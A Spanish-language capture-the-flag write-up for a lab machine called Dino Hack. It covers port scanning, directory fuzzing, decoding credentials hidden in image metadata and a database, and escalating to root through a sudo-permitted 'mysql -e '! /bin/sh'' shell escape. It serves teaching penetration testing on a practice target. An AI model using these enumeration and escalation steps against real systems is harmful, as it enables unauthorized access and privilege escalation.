### 1. Reconocimiento

#### Enumeración de puertos

Vamos a enumerar el sistema objetivo en busca de puertos que nos permitan acceder y buscar posibles vulnerabilidades en el sistema.

```bash
sudo nmap -p- -Pn -n -T5 -sSV --disable-arp 172.18.0.2 -vvv -oN Scan
```

<img src="/budahacksecurity/uploads/md_images/dino_hack/Shot-2025-03-29-121643.png" style="max-width:100%; border-radius:8px;">

Podemos observar que Nmap encontró 2 puertos abiertos en el sistema objetivo. Vamos a enumerar los scripts para esos puertos:

```bash
sudo nmap -p22,80 -Pn -n -T5 -sSVC --disable-arp -vvv -oN Scan 172.18.0.2
```

<img src="/budahacksecurity/uploads/md_images/dino_hack/Shot-2025-03-29-122040.png" style="max-width:100%; border-radius:8px;">

No encontramos nada relevante por el puerto 22, pero llama la atención la versión del sistema operativo, **Debian 10**, una versión antigua que puede contener vulnerabilidades.

#### Enumeración del puerto 80 / HTTP

En el puerto 80 observamos que está corriendo un servidor Apache con una página web titulada "Mundo de Dinosaurios".

<img src="/budahacksecurity/uploads/md_images/dino_hack/Shot-2025-03-29-122458.png" style="max-width:100%; border-radius:8px;">

Nos dan la bienvenida con información sobre el mundo de los dinosaurios, siendo el protagonista el *Tyrannosaurus Rex*. Al revisar el código fuente no encontramos nada relevante, así que fuzzeamos directorios:

```bash
ffuf -ic -c -w /usr/share/SecLists/Discovery/Web-Content/directory-list-lowercase-2.3-medium.txt:FUZZ -u http://172.18.0.2/FUZZ -mc 200,301 -e all
```

<img src="/budahacksecurity/uploads/md_images/dino_hack/Shot-2025-03-29-122925.png" style="max-width:100%; border-radius:8px;">

Al enumerar directorios/archivos encontramos tres, de los cuales dos nos llaman la atención. Revisamos el directorio `admin` pero no tenemos acceso.

<img src="/budahacksecurity/uploads/md_images/dino_hack/Shot-2025-03-29-123056.png" style="max-width:100%; border-radius:8px;">

Al revisar el archivo `info`, nos encontramos con un mensaje y un usuario.

<img src="/budahacksecurity/uploads/md_images/dino_hack/Shot-2025-03-29-123154.png" style="max-width:100%; border-radius:8px;">

Esta pista nos confirma que `dino` es un usuario en el sistema.

### 2. Explotación

Al revisar el directorio de imágenes encontramos la imagen del *Tyrannosaurus Rex*. La descargamos con `curl` o `wget`:

```bash
curl -O http://172.18.0.2/images/dino_hack.jpg
```

<img src="/budahacksecurity/uploads/md_images/dino_hack/Shot-2025-03-29-123524.png" style="max-width:100%; border-radius:8px;">

```bash
wget http://172.18.0.2/images/dino_hack.jpg
```

<img src="/budahacksecurity/uploads/md_images/dino_hack/Shot-2025-03-29-123634.png" style="max-width:100%; border-radius:8px;">

`exiftool` nos revela un comentario en la imagen.

<img src="/budahacksecurity/uploads/md_images/dino_hack/Shot-2025-03-29-123919.png" style="max-width:100%; border-radius:8px;">

Está codificado en hexadecimal. Para decodificarlo usamos `xxd`:

```bash
echo '64696e6f6861636b656c6d656a6f720a' | xxd -r -p
```

<img src="/budahacksecurity/uploads/md_images/dino_hack/Shot-2025-03-29-124127.png" style="max-width:100%; border-radius:8px;">

Con esta credencial accedemos por SSH como el usuario `dino`.

### 3. Post-explotación

#### Enumeración del sistema

Una vez dentro del sistema objetivo, enumeramos la máquina en busca de vías para escalar privilegios. Nos encontramos con un archivo oculto que revela un usuario llamado `Trex` y nos indica que revisemos la base de datos; encontramos otro texto codificado en hexadecimal.

<img src="/budahacksecurity/uploads/md_images/dino_hack/Shot-2025-03-29-125759.png" style="max-width:100%; border-radius:8px;">

Comprobamos si el sistema está corriendo MySQL.

<img src="/budahacksecurity/uploads/md_images/dino_hack/Shot-2025-03-29-125959.png" style="max-width:100%; border-radius:8px;">

En efecto, el sistema está corriendo MySQL. Decodificamos el texto hexadecimal:

```bash
echo '64696e6f3a25323756336c30633172253430707430725f32303235253231253237' | xxd -r -p
```

<img src="/budahacksecurity/uploads/md_images/dino_hack/Shot-2025-03-29-130313.png" style="max-width:100%; border-radius:8px;">

Obtenemos el usuario y la contraseña de la base de datos, pero la contraseña está codificada en URL; la decodificamos:

```bash
echo '%27V3l0c1r%40pt0r_2025%21%27' | sed 's/%\([0-9A-Fa-f][0-9A-Fa-f]\)/\\x\1/g' | xargs -0 printf
```

<img src="/budahacksecurity/uploads/md_images/dino_hack/Shot-2025-03-29-130747.png" style="max-width:100%; border-radius:8px;">

Entramos a la base de datos:

```bash
mysql -u user -p
```

Una vez dentro, revisamos los permisos del usuario actual:

```sql
SHOW GRANTS FOR CURRENT_USER();
```

<img src="/budahacksecurity/uploads/md_images/dino_hack/Shot-2025-03-29-130947.png" style="max-width:100%; border-radius:8px;">

Observamos que tenemos permiso de lectura sobre la base de datos `teropodos`. Revisamos sus tablas:

```sql
SHOW DATABASES;
USE teropodos;
SHOW TABLES;
SELECT * FROM <nombre_tabla>;
```

<img src="/budahacksecurity/uploads/md_images/dino_hack/Shot-2025-03-29-131535.png" style="max-width:100%; border-radius:8px;">

Vemos nombres de dinosaurios y descripciones codificadas en base64. El más llamativo es el `id 3`, que es `Trex`; su descripción puede ser su contraseña. La decodificamos:

```bash
echo 'NjMzMzRhNzg2MjMyNDY3MDY0NTg0ZTMxNjMzMjZiNGIwYQ==' | base64 -d
```

<img src="/budahacksecurity/uploads/md_images/dino_hack/Shot-2025-03-29-132458.png" style="max-width:100%; border-radius:8px;">

Está codificado en hexadecimal, lo decodificamos:

```bash
echo '63334a786232467064584e3163326b4b0a' | xxd -r -p
```

Y de nuevo en base64:

```bash
echo 'c3Jxb2FpdXN1c2kK' | base64 -d
```

<img src="/budahacksecurity/uploads/md_images/dino_hack/Shot-2025-03-29-132706.png" style="max-width:100%; border-radius:8px;">

Encontramos un texto que no tiene sentido. Tras varios intentos, resulta ser un cifrado de transposición por columnas; descifrándolo obtenemos la palabra `saurisquios` (un tipo de dinosaurio).

```
s a u
r i s
q u i
o s
```

### 4. Escalada de privilegios

Probamos la contraseña y, en efecto, pasamos a ser el usuario `Trex`.

<img src="/budahacksecurity/uploads/md_images/dino_hack/Shot-2025-03-29-133801.png" style="max-width:100%; border-radius:8px;">

Al ejecutar `sudo -l` vemos que el usuario puede ejecutar `mysql` como root. Aprovechamos esta vulnerabilidad para escalar a root.

<img src="/budahacksecurity/uploads/md_images/dino_hack/Shot-2025-03-29-142815.png" style="max-width:100%; border-radius:8px;">

<img src="/budahacksecurity/uploads/md_images/dino_hack/Shot-2025-03-29-142944.png" style="max-width:100%; border-radius:8px;">

```
sudo mysql -e '! /bin/sh'
```

<img src="/budahacksecurity/uploads/md_images/dino_hack/Shot-2025-03-29-143137.png" style="max-width:100%; border-radius:8px;">

Obtenemos una shell como `root`, completando la máquina Dino Hack.
